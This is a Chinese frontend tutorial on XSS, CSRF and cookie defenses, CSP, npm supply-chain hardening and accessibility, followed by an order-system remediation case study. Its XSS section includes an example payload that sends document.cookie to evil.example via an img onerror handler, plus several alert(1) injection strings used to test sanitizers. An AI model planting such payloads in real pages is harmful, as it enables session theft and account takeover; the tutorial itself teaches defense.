---
title: "Web安全与可访问性"
category: "04-前端"
---

# Web安全与可访问性

> 前端的攻击面集中在三处：把不可信字符串当代码执行、让浏览器带着凭证发出非本意请求、把构建产物连同依赖一起交出去。这篇按这三条线讲 XSS、CSRF 与鉴权、依赖供应链，再落到可访问性的键盘、焦点、读屏与对比度。
>
> 学完能判断一段渲染代码的注入风险，能配出可上线的 CSP 与 Cookie 策略，能把订单类表单做到键盘与读屏可用。

## 一、XSS

XSS 的本质是浏览器把一段不可信字符串当成了代码。字符串来自用户输入、第三方接口、URL，甚至自己的数据库；只要中途有一处把它拼进可执行上下文，攻击就成立。

### 1.1 三种类型

按载荷存放的位置分三类。

| 类型 | 载荷存放 | 触发路径 | 常见入口 |
|---|---|---|---|
| 存储型 | 服务端数据库 | 写入后每次渲染都执行 | 订单备注、客户名称、商品标题 |
| 反射型 | 当次请求参数 | 服务端把参数原样写回页面 | 搜索关键词、错误提示、跳转地址 |
| DOM 型 | 浏览器内的字符串 | 前端脚本把不可信值写进危险 API | `location.hash`、`innerHTML`、`postMessage` |

存储型影响面最大：一条备注进库，所有打开该订单的人都会中招，包括管理员。

```js
// 服务端返回的备注被直接拼进 HTML
const note = order.remark // "<img src=x onerror=fetch('//evil.example/c?'+document.cookie)>"
container.innerHTML = `<p class="note">${note}</p>`
```

```text
预期结果：页面插入一个加载失败的 img，onerror 执行，cookie 被发往外部域
```

反射型与 DOM 型的差别在于载荷是否经过服务端。DOM 型完全发生在前端，服务端日志里看不到，WAF 也拦不住。

```js
// hash 由攻击者构造，链接形如 /orders#<img src=x onerror=alert(1)>
document.querySelector('#tip').innerHTML = decodeURIComponent(location.hash.slice(1))
```

```text
预期结果：打开构造好的链接，alert(1) 在页面域内执行
```

### 1.2 注入点

注入点按上下文分类，不同上下文的转义规则不同。同一条字符串在 HTML 文本里安全，放进属性或 script 里就可能逃逸。

| 上下文 | 危险写法 | 处理方式 |
|---|---|---|
| HTML 文本 | `el.innerHTML = v` | HTML 实体转义，或改用 `textContent` |
| 属性值 | `<div title="${v}">` | 属性转义，引号必须转；事件属性禁用 |
| URL | `<a href="${v}">` | 校验协议，只放行 `http` `https` `mailto` |
| 内联脚本 | `<script>var a = "${v}"</script>` | JSON 序列化并转义 `<`，或改用 `data-*` 传值 |
| 样式 | `style="background:${v}"` | 白名单颜色与长度单位，禁止 `url(` |
| 富文本 | `innerHTML = v` | 白名单过滤标签与属性 |

URL 位置的风险集中在协议上。

```js
// 危险：javascript: 协议可以直接执行脚本
link.href = userInput

// 安全：先解析，再按白名单放行
function safeHref(raw) {
  const url = new URL(raw, location.origin)
  const ok = ['http:', 'https:', 'mailto:']
  return ok.includes(url.protocol) ? url.href : '#'
}

safeHref('javascript:alert(1)')
safeHref('https://example.com/a?b=1')
```

```text
预期输出：
#
https://example.com/a?b=1
```

### 1.3 转义与过滤

转义处理字符，过滤处理结构。两者目的不同，不能互相替代。

```js
const MAP = { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }

function escapeHtml(s) {
  return String(s).replace(/[&<>"']/g, (c) => MAP[c])
}

escapeHtml('<img src=x onerror=alert(1)>')
```

```text
预期输出：&lt;img src=x onerror=alert(1)&gt;
```

需要保留格式的场景（备注、工单回复、公告）不能整体转义，否则换行与列表全部丢失。这类输入要先解析成 DOM，再按白名单重建。

```js
const ALLOWED_TAGS = new Set(['P', 'BR', 'STRONG', 'EM', 'UL', 'OL', 'LI', 'A'])
const ALLOWED_ATTR = { A: new Set(['href', 'title']) }

function sanitize(html) {
  const doc = new DOMParser().parseFromString(html, 'text/html')

  const walk = (node) => {
    for (const child of [...node.childNodes]) {
      if (child.nodeType === Node.TEXT_NODE) continue
      if (child.nodeType !== Node.ELEMENT_NODE || !ALLOWED_TAGS.has(child.tagName)) {
        child.remove()
        continue
      }
      for (const attr of [...child.attributes]) {
        const allowed = ALLOWED_ATTR[child.tagName]
        if (!allowed || !allowed.has(attr.name)) child.removeAttribute(attr.name)
      }
      if (child.tagName === 'A') {
        const href = child.getAttribute('href') || ''
        if (!/^https?:\/\//i.test(href)) child.removeAttribute('href')
      }
      walk(child)
    }
  }

  walk(doc.body)
  return doc.body.innerHTML
}

sanitize('<p>加急 <img src=x onerror=alert(1)></p><a href="javascript:alert(1)">单号</a>')
```

```text
预期输出：<p>加急 </p><a>单号</a>
```

白名单的边界在属性：`href` 的 `javascript:`、`src` 的 `data:text/html`、`svg` 内的 `onload`、`style` 里的 `expression`。白名单只放行确定安全的标签与属性，比黑名单稳定；黑名单永远漏一个。

### 1.4 CSP

CSP 是浏览器层面的最后一道闸。它规定页面能加载哪些源、能执行哪些脚本，即使转义漏了一处，内联脚本也执行不了。

```http
Content-Security-Policy:
  default-src 'self';
  script-src 'self' 'nonce-r4nd0m' 'strict-dynamic';
  style-src 'self' 'unsafe-inline';
  img-src 'self' data: https://cdn.example.com;
  connect-src 'self' https://api.example.com;
  frame-ancestors 'none';
  base-uri 'none';
  object-src 'none';
  form-action 'self';
  report-uri /csp/report
```

| 指令 | 管什么 | 常见取值 |
|---|---|---|
| `default-src` | 其余指令的兜底 | `'self'` |
| `script-src` | 脚本来源与内联执行 | `'self' 'nonce-...' 'strict-dynamic'` |
| `style-src` | 样式来源与内联样式 | `'self' 'unsafe-inline'` |
| `img-src` | 图片与 favicon | `'self' data: https://cdn...` |
| `connect-src` | fetch、XHR、WebSocket | `'self' https://api...` |
| `frame-ancestors` | 谁能用 iframe 嵌入本页 | `'none'` |
| `base-uri` | `<base>` 可指向哪里 | `'none'` |
| `form-action` | 表单可提交到哪 | `'self'` |

`'unsafe-inline'` 与 nonce 不能共存生效：写了 nonce，浏览器会忽略 `'unsafe-inline'`。上线前先用 `Content-Security-Policy-Report-Only` 跑一周，收集违规再收敛。

```text
预期输出（Report-Only 期间的控制台与上报）：
Refused to execute inline script because it violates the following Content Security Policy directive:
"script-src 'self' 'nonce-r4nd0m'"
```

边界：CSP 挡不住服务端渲染时已拼进 HTML 的持久化载荷在别处执行，也挡不住同源下的合法接口被滥用。它是纵深防御的一层，不替代转义。

### 1.5 危险 API 清单

前端能执行字符串的入口有限，收敛成一张清单便于审查。

| API | 风险 | 替代 |
|---|---|---|
| `innerHTML` / `outerHTML` | 解析并执行标签 | `textContent`、`replaceChildren` |
| `insertAdjacentHTML` | 同上 | 构造节点后 `append` |
| `document.write` | 解析期注入，可覆盖整页 | 不用 |
| `eval` / `new Function` | 直接执行字符串 | 显式分支或映射表 |
| `setTimeout("code")` | 字符串被当代码 | 传函数 |
| `location.href = v` | `javascript:` 协议 | 校验协议 |
| `setAttribute('onclick', v)` | 事件属性可执行 | `addEventListener` |
| `v-html` / `dangerouslySetInnerHTML` | 框架的显式逃生门 | 先过白名单 |

框架的逃生门命名已经说明问题：`dangerouslySetInnerHTML` 里的 dangerously 不是修辞。每出现一次，审查时都要追到数据来源。

## 二、CSRF 与鉴权

CSRF 利用的是浏览器自动携带凭证的行为。攻击者不需要读到响应，只需要让浏览器发出一个带 cookie 的请求。

### 2.1 成立条件

三个条件同时满足才成立：凭证自动携带、参数可预测、服务端不校验请求来源。

```mermaid
flowchart LR
  A["用户登录 bank.example"] --> B["浏览器存下会话 Cookie"]
  B --> C["访问 evil.example"]
  C --> D["页面里藏表单 action=bank.example/transfer"]
  D --> E["浏览器自动带上 bank 的 Cookie"]
  E --> F["服务端按已登录处理"]
  F --> G["转账成功 用户无感知"]
  classDef blue fill:#eff6ff,stroke:#93c5fd,color:#1e3a8a;
  classDef green fill:#ecfdf5,stroke:#86efac,color:#166534;
  classDef amber fill:#fffbeb,stroke:#fcd34d,color:#92400e;
  classDef gray fill:#f8fafc,stroke:#cbd5e1,color:#334155;
  class A,B blue;
  class C,D gray;
  class E,F amber;
  class G green;
```

关键点在攻击者读不到响应。跨域读响应被同源策略挡住，但请求已经发出、已经生效。这解释了 CSRF 的目标通常是有副作用的写操作：改密码、下单、转账、删除。

### 2.2 Cookie 属性

| 属性 | 作用 | 订单系统的取值 |
|---|---|---|
| `HttpOnly` | 禁止 JS 读取 | 会话 cookie 必开 |
| `Secure` | 仅 HTTPS 发送 | 生产必开 |
| `SameSite` | 跨站请求是否带 cookie | `Lax` 或 `Strict` |
| `Domain` | 生效域 | 不写则仅当前域 |
| `Path` | 生效路径 | `/` |
| `Max-Age` | 有效期 | 会话 8 小时，记住登录 7 天 |

`SameSite` 三档的差别决定防御强度。`Strict` 在跨站请求下完全不发送，代价是从外部链接进入后台会显示未登录；`Lax` 只允许顶层 GET 导航携带，POST 与 iframe 不带，覆盖绝大多数后台场景；`None` 允许全部跨站携带，必须同时加 `Secure`，只用于确实需要被嵌入的页面。

`Lax` 是 Chrome 的默认值，显式写出更稳。不同浏览器与旧版本对默认值的处理不一致，依赖默认值会在某个版本上突然失效。

```http
Set-Cookie: sid=8f3a...; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=28800
```

```text
预期结果：DevTools 的 Application 面板中，该 Cookie 的 HttpOnly、Secure、SameSite=Lax 三项均为勾选状态
```

### 2.3 双提交与同步器

`SameSite` 覆盖不到两类场景：需要跨站携带 cookie 的嵌入页、尚未升级的旧浏览器。这时用 Token。

同步器模式把 token 存进服务端会话，每个写请求带上，服务端比对。双提交模式不存会话，直接把随机值写进 cookie 与请求头，服务端比对两者是否一致。

```js
// cookie 由服务端下发，请求头由前端从 cookie 读出后回填
function csrfFetch(url, options = {}) {
  const token = document.cookie
    .split('; ')
    .find((row) => row.startsWith('csrf='))
    ?.split('=')[1]

  return fetch(url, {
    ...options,
    credentials: 'same-origin',
    headers: { ...options.headers, 'X-CSRF-Token': token ?? '' },
  })
}

await csrfFetch('/api/orders/1001/refund', {
  method: 'POST',
  body: JSON.stringify({ amount: 128 }),
})
```

```text
预期结果：
请求头带 X-CSRF-Token，服务端比对 cookie 与请求头一致后返回 200
缺少或不一致：403 {"code":"CSRF_INVALID"}
```

双提交的前提是攻击者读不到 cookie。子域被攻陷时可以写入父域 cookie，这种模式会失效；同步器模式不受影响，代价是要存会话。

### 2.4 凭证放在哪

| 位置 | XSS 可读 | CSRF 风险 | 适合 |
|---|---|---|---|
| `localStorage` | 可读 | 无，不自动携带 | 短期的非敏感 token |
| `sessionStorage` | 可读 | 无 | 单标签页会话 |
| 内存变量 | 可读 | 无 | 最短生命周期，刷新即失效 |
| `HttpOnly` Cookie | 不可读 | 有，需 CSRF 防御 | 会话主凭证 |

没有一种位置同时免疫 XSS 与 CSRF。放 `HttpOnly` cookie，用 CSRF 防御换 XSS 抗性；放 `localStorage`，用 XSS 抗性换 CSRF 免疫。B 端后台的取舍通常是前者，因为 XSS 的后果更重：一次 XSS 可以读走全部 token，一次 CSRF 只能发一个请求。

边界：任何前端存储都挡不住已经发生的 XSS。凭证保护的上限由 XSS 防御决定，不由存储位置决定。

## 三、依赖与供应链

前端产物的绝大部分代码不是自己写的。一次安装会拉进几百个包，每个包都能在安装时或运行时执行代码。

```mermaid
flowchart TD
  A["package.json 声明范围"] --> B["registry 解析版本"]
  B --> C["lockfile 固定版本与哈希"]
  C --> D["下载 tarball"]
  D --> E["执行 postinstall 脚本"]
  E --> F["进入构建产物"]
  F --> G["线上运行"]
  B -->|"包名抢注"| X["恶意 tarball"]
  E -->|"脚本投毒"| X
  X --> F
  classDef blue fill:#eff6ff,stroke:#93c5fd,color:#1e3a8a;
  classDef green fill:#ecfdf5,stroke:#86efac,color:#166534;
  classDef amber fill:#fffbeb,stroke:#fcd34d,color:#92400e;
  classDef gray fill:#f8fafc,stroke:#cbd5e1,color:#334155;
  class A,C blue;
  class B,D,E,F green;
  class G amber;
  class X gray;
```

链条上有四个可介入的位置：声明范围、lockfile、安装脚本、产物来源。每一处都有对应的收紧手段。

### 3.1 lockfile

`package.json` 写范围，lockfile 写确定版本。没有 lockfile，同一次提交在不同机器上装出的依赖树不同。

```json
{
  "dependencies": {
    "dayjs": "^1.11.10",
    "axios": "~1.6.7"
  }
}
```

`^` 允许次版本升级，`~` 只允许补丁位，精确版本完全不动。范围越宽，行为变化与投毒的可乘之机越多。`*` 与 `latest` 在任何项目里都不可接受。

```bash
npm ci
```

```text
预期输出：按 package-lock.json 安装，node_modules 与 lockfile 完全一致
npm ci 会先删除 node_modules；lockfile 与 package.json 不一致时直接失败，不静默修补
```

CI 用 `npm ci` 而不是 `npm install`。`install` 会在范围允许时升级并改写 lockfile，等于每次构建都在换依赖。

### 3.2 审计

```bash
npm audit --omit=dev --audit-level=high
```

```text
预期输出示例：
found 0 vulnerabilities
或
2 high severity vulnerabilities
  axios  <1.6.0  Severity: high  SSRF in axios
  fix available via `npm audit fix --force`
```

| 结论 | 处置 |
|---|---|
| 有补丁，补丁位 | 直接升 |
| 有补丁，跨大版本 | 评估 changelog 后排期，不当场升 |
| 无补丁，可达 | 换包或加中间层拦截 |
| 无补丁，不可达 | 记录，设定复查日期 |
| 传递依赖 | 用 `overrides` 提升，或等上游 |

审计结果要落到工单，不能只看当次输出。告警天天有，没人处理等于没有。

### 3.3 安装脚本与发布权限

`postinstall` 在安装时执行任意命令，是供应链攻击常用的落点。

```ini
# .npmrc
ignore-scripts=true
```

代价是 `esbuild`、`sharp`、`playwright` 这类需要下载二进制的包要单独放行。

```bash
npm rebuild esbuild sharp
```

```text
预期输出：仅这两个包执行安装脚本，其余包跳过
```

发布侧的权限面同样要收：发布令牌只给必要的 scope 并开启 2FA；CI 令牌只读、短期、按环境隔离；内部包走私有 registry，外部包经代理与缓存；新增依赖要说明理由，看维护者、下载量、最近提交。

边界：私有源与代理能挡住包名抢注与中间人，挡不住上游维护者主动投毒。锁定版本、延迟升级、审查 diff 仍然必要。

### 3.4 产物与来源

构建产物要能追到提交。资源加 hash、sourcemap 私有上传、发布记录绑定 commit，缺一项就查不到线上跑的是哪份代码。

```text
assets/index-8f3a2c1d.js        入口
assets/vendor-4b7e9a02.js       第三方
assets/index-8f3a2c1d.js.map     私有存储，不随产物发布
```

hash 的作用不只是缓存。文件名与内容绑定后，线上出现未预期的文件，就是来源被替换的信号。

## 四、可访问性

可访问性的判定标准很具体：只用键盘能完成全部操作、读屏能读出控件是什么与当前状态、焦点始终可见、文字与背景的对比度达标。

### 4.1 键盘

| 按键 | 期望 |
|---|---|
| Tab | 按 DOM 顺序前进 |
| Shift + Tab | 后退 |
| Enter | 触发链接与按钮、提交表单 |
| Space | 勾选、按下按钮、翻页 |
| Esc | 关闭弹层、取消编辑 |
| 方向键 | 单选组、菜单、标签页内移动 |

页面开头放一个跳转链接，跳过导航直达主体。

```html
<a class="skip" href="#main">跳到主内容</a>
<main id="main" tabindex="-1">...</main>
```

```css
.skip {
  position: absolute;
  left: -9999px;
}

.skip:focus {
  left: 8px;
  top: 8px;
  background: #fff;
  padding: 8px 12px;
}
```

```text
预期结果：页面加载后按一次 Tab，跳转链接出现在左上角；回车后焦点落到 main
```

### 4.2 焦点

弹层打开时焦点进入弹层，关闭时回到触发元素。用 `div` 自建弹层要手写焦点陷阱、Esc 关闭、背景滚动锁，任一项漏掉都会让键盘用户卡住。

```js
function openDialog(dialog, trigger) {
  const first = dialog.querySelector('input, button, [href]')
  dialog.showModal()
  first?.focus()
  dialog.addEventListener('close', () => trigger.focus(), { once: true })
}
```

```text
预期结果：打开弹层后焦点在第一个可聚焦元素；Esc 关闭后焦点回到触发按钮
```

用 `inert` 把背景内容移出可访问树，比手动给每个元素加 `tabindex="-1"` 可靠。`inert` 同时挡住焦点、指针与读屏，恢复时只需移除一个属性。

### 4.3 读屏

| 需求 | 原生做法 | 需要 ARIA 时 |
|---|---|---|
| 按钮 | `<button>` | 无 |
| 开关 | `<input type="checkbox">` | `role="switch"` + `aria-checked` |
| 弹层 | `<dialog>` | `aria-modal` + `aria-labelledby` |
| 标签页 | 无 | `role="tablist"` / `tab` / `tabpanel` |
| 折叠 | `<details>` | `aria-expanded` + `aria-controls` |
| 进度 | `<progress>` | `role="progressbar"` + `aria-valuenow` |
| 表格 | `<table>` + `th scope` | `aria-sort` |
| 提示 | 无 | `role="status"` 或 `role="alert"` |

列表刷新、表单保存这类没有焦点变化的结果，用 live region 播报。

```html
<p id="toast" role="status" aria-live="polite"></p>
```

```js
function announce(text) {
  document.querySelector('#toast').textContent = text
}

announce('订单 #1001 已保存')
```

```text
预期结果：读屏在空闲时播报「订单 #1001 已保存」，不打断当前朗读
```

`role="alert"` 会打断当前朗读，只用于错误；普通成功提示用 `role="status"`。live region 必须先在 DOM 里存在，内容变化才会被播报；动态创建整个区域再填字，多数读屏不读。

### 4.4 对比度与动效

| 内容 | 最低对比度 |
|---|---|
| 正文 | 4.5:1 |
| 大字（18.66px 粗体或 24px 常规） | 3:1 |
| 图标、边框、焦点环等非文本 | 3:1 |
| 禁用态 | 不受此限，但需可辨认 |

```css
:root {
  --text: #111827;
  --muted: #4b5563;
  --brand: #2563eb;
}

:focus-visible {
  outline: 2px solid var(--brand);
  outline-offset: 2px;
}

@media (prefers-reduced-motion: reduce) {
  * {
    animation-duration: 0.01ms !important;
    transition-duration: 0.01ms !important;
  }
}
```

`outline: none` 是可访问性问题里出现频率最高的一条。美化焦点环用 `:focus-visible` 改颜色与偏移，删掉等于让键盘用户失去位置。

边界：自动化对比度检查只覆盖静态 DOM。弹层、hover 态、图表色块要人工抽查；`prefers-reduced-motion` 只影响声明了动画的元素，JS 驱动的动画要单独判断。

## 五、案例实践

### 5.1 案例背景

一个 B 端订单管理 SaaS，620 家付费客户，客单价 3.87 万元/年（示例）。订单备注支持富文本，客服、仓库、客户三方都能编辑；退款入口按角色控制，只有财务与主管可见。

上线前的渗透测试报了三个问题：备注里的 `img onerror` 能执行；同一条备注在客户门户渲染，形成存储型 XSS；退款接口只靠前端隐藏按钮，直接构造请求即可调用。

### 5.2 案例实操

第一步，收敛渲染入口。

所有备注渲染改为同一个组件，组件内部只走白名单。

```js
const ALLOWED = new Set(['P', 'BR', 'STRONG', 'EM', 'UL', 'OL', 'LI'])

export function renderNote(html) {
  const doc = new DOMParser().parseFromString(html, 'text/html')

  const walk = (node) => {
    for (const child of [...node.childNodes]) {
      if (child.nodeType === Node.TEXT_NODE) continue
      if (child.nodeType !== Node.ELEMENT_NODE || !ALLOWED.has(child.tagName)) {
        child.remove()
        continue
      }
      for (const attr of [...child.attributes]) child.removeAttribute(attr.name)
      walk(child)
    }
  }

  walk(doc.body)
  return doc.body.innerHTML
}

renderNote('<p>加急 <img src=x onerror=alert(1)></p>')
```

```text
预期输出：<p>加急 </p>
```

服务端同时做一次过滤，前端过滤只负责展示层。两层用同一份白名单配置，集中维护，避免规则漂移。

```mermaid
flowchart LR
  A["客服编辑备注"] --> B["前端白名单过滤"]
  B --> C["POST /api/orders/:id/notes"]
  C --> D["服务端同规则过滤"]
  D --> E["存入 note 表"]
  E --> F["订单页渲染"]
  E --> G["客户门户渲染"]
  F --> H["统一渲染组件"]
  G --> H
  classDef blue fill:#eff6ff,stroke:#93c5fd,color:#1e3a8a;
  classDef green fill:#ecfdf5,stroke:#86efac,color:#166534;
  classDef amber fill:#fffbeb,stroke:#fcd34d,color:#92400e;
  classDef gray fill:#f8fafc,stroke:#cbd5e1,color:#334155;
  class C blue;
  class B,D,E green;
  class A amber;
  class F,G,H gray;
```

两个渲染入口共用一个组件，是这次改造能一次覆盖三条路径的原因。入口分散时，每加一个页面都要重新审一遍渲染代码。

第二步，补权限与请求校验。

退款接口在后端校验角色，前端隐藏只是体验。写请求统一走双提交 token。

```ts
type Role = 'agent' | 'warehouse' | 'finance' | 'admin'

const CAN_REFUND: Record<Role, boolean> = {
  agent: false,
  warehouse: false,
  finance: true,
  admin: true,
}

export function refund(role: Role, orderId: string) {
  if (!CAN_REFUND[role]) throw new Error('FORBIDDEN')
  return csrfFetch(`/api/orders/${orderId}/refund`, { method: 'POST' })
}
```

```text
预期结果：
agent 调用      → 前端抛 FORBIDDEN，不发请求
直接构造请求    → 服务端返回 403 {"code":"FORBIDDEN"}
finance 调用    → 200，退款单创建
```

第三步，可访问性与验证。

弹层换成原生 `dialog`，表单补 label 与错误播报，焦点环统一。

```html
<dialog id="refund-dialog" aria-labelledby="refund-title">
  <h2 id="refund-title">发起退款</h2>
  <form method="dialog">
    <label for="refund-amount">退款金额</label>
    <input id="refund-amount" name="amount" type="number" min="0.01" step="0.01" required aria-describedby="refund-help">
    <p id="refund-help">最多可退 ¥128.00，含运费。</p>
    <p id="refund-error" role="alert"></p>
    <button value="cancel">取消</button>
    <button value="ok">提交</button>
  </form>
</dialog>
```

```text
预期结果：Tab 进入弹层，焦点落在金额输入框；金额为空提交，读屏播报「退款金额，必填」；Esc 关闭后焦点回到「发起退款」
```

验证按七项走，每项都有可复现的判定。

| 项 | 方法 | 通过标准 |
|---|---|---|
| 注入 | 备注写入 8 条载荷 | 全部被转义或移除，无脚本执行 |
| 越权 | agent 角色直接调退款 | 403，无退款单 |
| CSRF | 跨站表单提交 | 403，token 校验失败 |
| CSP | Report-Only 跑 7 天 | 违规为 0 后转正式 |
| 键盘 | 只用键盘走完退款 | 无鼠标操作 |
| 读屏 | VoiceOver 与 NVDA 各走一遍 | 弹层、错误、结果均可播报 |
| 对比度 | 抽查正文、按钮、状态标签 | 正文不低于 4.5:1 |

### 5.3 案例结果

```text
注入载荷拦截        8 / 8
存储型 XSS 复现     3 条路径全部关闭
越权调用            403，0 张退款单生成
CSRF 跨站请求       100% 拒绝
CSP 违规            收敛后 0 条/天
键盘完成退款        9 次 Tab，0 次鼠标
读屏可播报节点      12 → 31
对比度不达标项      17 → 2
备注渲染组件        6 处 → 1 处
```
